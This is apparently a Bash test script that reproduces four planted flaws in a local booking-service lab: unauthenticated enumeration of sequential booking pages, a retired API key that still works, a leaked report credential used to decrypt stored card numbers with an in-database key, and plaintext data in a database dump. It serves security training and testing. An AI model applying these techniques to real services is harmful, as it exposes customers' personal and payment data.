#!/usr/bin/env bash
# main（脆弱性のある構成）で、4つの不備がそれぞれ成立することを確かめる。
# 1件でも期待と違えば終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-21420}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-trip-booking-lab"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

# 実行のたびに変わる目印
RUN_ID="$(python3 -c 'import secrets; print(secrets.token_hex(4))')"
ACCOUNT_MARK="$(python3 -c 'import secrets; print("7" + "".join(secrets.choice("0123456789") for _ in range(6)))')"

# http_req METHOD PATH OUTFILE [TOKEN] [JSON_BODY] -> HTTP 状態を標準出力へ（接続できなければ 000）
http_req() {
  if [[ $# -lt 3 ]]; then
    echo "INTERNAL ERROR: http_req needs at least 3 args, got $#" >&2
    exit 1
  fi
  local method="$1" path="$2" out="$3" token="${4:-}" body="${5:-}"
  local args=(-sS --noproxy '*' -m 5 --path-as-is -o "$out" -w '%{http_code}' -X "$method")
  if [[ -n "$token" ]]; then
    args+=(-H "Authorization: Bearer ${token}")
  fi
  if [[ -n "$body" ]]; then
    args+=(-H "Content-Type: application/json" --data "$body")
  fi
  curl "${args[@]}" "${BASE_URL}${path}" 2>/dev/null || true
}

echo "=== [0] Waiting for ${SERVICE_ID} (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS --noproxy '*' -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-trip-booking-lab" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: ${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

echo "=== [1] Code layer: booking completion page without login / owner check ==="
body="{\"route_name\":\"サンプル駅前 → サンプル空港\",\"depart_at\":\"2026-10-01 08:00\",\"passenger_name\":\"再現 ${RUN_ID}\",\"passenger_phone\":\"090-0000-0077\",\"passenger_email\":\"repro@example.invalid\",\"seat_count\":1}"
code="$(http_req POST /api/bus/bookings "$TMP_DIR/create.json" tok_member_yamada "$body")"
if [[ "$code" != "201" ]]; then
  echo "FAIL: owner could not create a booking (HTTP ${code})" >&2
  exit 1
fi
new_code="$(python3 -c 'import json,sys; print(json.load(open(sys.argv[1]))["booking_code"])' "$TMP_DIR/create.json")"

# 未ログインのまま、連番の予約番号を順に開く（機械的な閲覧）
python3 - "$new_code" <<'PY'
import re, sys
code = sys.argv[1]
m = re.fullmatch(r"BUS-(\d+)", code)
if not m:
    sys.exit(f"FAIL: expected sequential booking code, got {code}")
print(f"new booking code = {code} (sequential)")
PY
for n in 260801 260802 260803 260804 260805 260806; do
  st="$(http_req GET "/bus/complete/BUS-${n}" "$TMP_DIR/seed_${n}.html")"
  if [[ "$st" != "200" ]]; then
    echo "FAIL: expected unauthenticated 200 for BUS-${n}, got ${st}" >&2
    exit 1
  fi
done
st="$(http_req GET "/bus/complete/${new_code}" "$TMP_DIR/new_unauth.html")"
st_other="$(http_req GET "/bus/complete/${new_code}" "$TMP_DIR/new_other.html" tok_member_sato)"
python3 - "$TMP_DIR" "$st" "$st_other" "$RUN_ID" <<'PY'
import pathlib, sys
d = pathlib.Path(sys.argv[1]); st, st_other, run_id = sys.argv[2], sys.argv[3], sys.argv[4]
seed = "".join((d / f"seed_{n}.html").read_text(encoding="utf-8") for n in range(260801, 260807))
for name in ("山田 太郎", "佐藤 花子", "鈴木 一郎", "090-0000-0011", "ichiro.suzuki@example.invalid"):
    if name not in seed:
        sys.exit(f"FAIL: expected '{name}' in unauthenticated completion pages")
marker = f"再現 {run_id}"
if st != "200" or marker not in (d / "new_unauth.html").read_text(encoding="utf-8"):
    sys.exit(f"FAIL: expected unauthenticated access to the new booking (HTTP {st})")
if st_other != "200" or marker not in (d / "new_other.html").read_text(encoding="utf-8"):
    sys.exit(f"FAIL: expected another member to read the new booking (HTTP {st_other})")
print("REPRODUCED [1]: 6 seeded + 1 new completion pages were readable without login, and by a non-owner member.")
PY

echo "=== [2] Config layer: retired link permission still works from outside ==="
lk_args=(-sS --noproxy '*' -m 5 -H "X-Link-Client: lab_link_legacy_2024" -H "X-Link-Key: demo_link_key_legacy")
st="$(curl "${lk_args[@]}" -o "$TMP_DIR/link_legacy.json" -w '%{http_code}' "${BASE_URL}/internal/link/reservations" 2>/dev/null || true)"
if [[ "$st" != "200" ]]; then
  echo "FAIL: expected legacy link client to get 200 via the public gateway, got ${st}" >&2
  exit 1
fi
python3 - "$TMP_DIR/link_legacy.json" <<'PY'
import json, sys
d = json.load(open(sys.argv[1], encoding="utf-8"))
rows = d.get("reservations") or []
passports = sorted(r.get("passport_no") for r in rows)
if passports != ["TZ0000011", "TZ0000022", "TZ0000033"]:
    sys.exit(f"FAIL: expected 3 passport numbers, got {passports}")
print(f"REPRODUCED [2]: retired client 'lab_link_legacy_2024' (retire_by 2024-12-31) read {len(rows)} reservations with passport numbers through the public gateway.")
PY

echo "=== [3] Privilege layer: leaked report credential reads PII, backup copy, and the legacy key ==="
docker compose exec -T app python3 - <<'PY'
import sys
import psycopg

dsn = "postgresql://lab_report_svc:demo_report_pass@db:5432/lab_booking"
with psycopg.connect(dsn, autocommit=True) as conn:
    live = conn.execute("SELECT account_number FROM refund_accounts ORDER BY refund_id LIMIT 3").fetchall()
    backup = conn.execute("SELECT account_number FROM lab_backup.refund_accounts_2022 ORDER BY refund_id").fetchall()
    key = conn.execute("SELECT setting_value FROM lab_app_settings WHERE setting_key = 'legacy_card_cipher_key'").fetchone()
    cards = conn.execute(
        "SELECT pgp_sym_decrypt(card_number_enc, %s) FROM legacy_fee_logs ORDER BY log_ref", (key[0],)
    ).fetchall()
    passports = conn.execute("SELECT passport_no FROM air_reservations").fetchall()
if [r[0] for r in live] != ["9990011", "9990022", "9990033"]:
    sys.exit(f"FAIL: expected plaintext refund accounts, got {live}")
if len(backup) != 3:
    sys.exit(f"FAIL: expected 3 rows in backup copy, got {len(backup)}")
if [c[0] for c in cards] != ["4111111111111111", "5555555555554444", "4012888888881881"]:
    sys.exit("FAIL: expected legacy card numbers to be decryptable with the key stored in the same DB")
if len(passports) != 3:
    sys.exit("FAIL: expected report role to read passport numbers")
print("REPRODUCED [3]: report role read plaintext accounts, the backup copy, passports, and decrypted 3 legacy card numbers with the in-DB key.")
PY

echo "=== [4] Data layer: plaintext account numbers, leftover log, backup copy, and key stored with data ==="
body="{\"bank_code\":\"0001\",\"branch_code\":\"001\",\"account_number\":\"${ACCOUNT_MARK}\",\"holder_kana\":\"ヤマダ タロウ\"}"
code="$(http_req POST /api/refund-accounts "$TMP_DIR/refund.json" tok_member_yamada "$body")"
if [[ "$code" != "201" ]]; then
  echo "FAIL: refund account registration failed (HTTP ${code})" >&2
  exit 1
fi
docker compose exec -T db pg_dump -U postgres -d lab_booking --data-only > "$TMP_DIR/dump.sql"
python3 - "$TMP_DIR/dump.sql" "$ACCOUNT_MARK" <<'PY'
import pathlib, sys
dump = pathlib.Path(sys.argv[1]).read_text(encoding="utf-8")
mark = sys.argv[2]
if len(dump) < 1000:
    sys.exit("FAIL: pg_dump output looks empty")
for needle, label in (
    (mark, "account number registered in this run"),
    ("9990011", "seeded account number"),
    ("LFL-2018-0001", "leftover fee log"),
    ("demo_legacy_cipher_key", "cipher key stored with data"),
    ("refund_accounts_2022", "backup copy"),
):
    if needle not in dump:
        sys.exit(f"FAIL: expected {label} in the database dump")
print(f"REPRODUCED [4]: DB dump contains the new account number {mark} in plaintext, the leftover log, the backup copy, and the legacy key.")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
